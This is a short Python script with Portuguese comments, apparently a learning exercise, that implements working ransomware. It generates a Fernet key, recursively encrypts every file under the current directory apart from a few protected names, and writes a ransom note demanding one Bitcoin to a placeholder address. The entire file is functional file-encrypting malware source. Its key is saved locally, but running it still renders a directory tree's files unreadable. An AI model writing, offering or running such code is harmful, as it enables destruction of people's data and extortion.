from cryptography.fernet import Fernet
import os  

# 1 Gerar uma chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key()
    with open ("chave.key", "wb") as chave_file:
        chave_file.write(chave)

# 2 Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()

# 3 Criptografar um unico arquivo
def criptografar_arquivo(arquivo, chave):
    f=Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

# 4 Encontrar arquivos para encriptografar
def encontrar_arquivos(diretorio):
    lista = []
    protegidos = {
        os.path.basename(__file__),
        "ransonware.py",
        "descriptografar.py",
        "LEIA ISSO.txt",
        "readme.md",
    }
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome not in protegidos and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

# 5 Criar mensagem de resgate
def criar_mensagem_resgate():

    with open("LEIA ISSO.txt", "w") as file:
        file.write("Seus arquivos foram criptografados!\n")
        file.write("Para recuperá-los, envie 1 Bitcoin para o endereço XYZ.\n")
        file.write("Depois de enviar o pagamento, mande o comprovante e enviaremos a chave de recuperação\n")



# 6 Execução principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos(".")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransomware executado com sucesso!")


if __name__ == "__main__":
    main()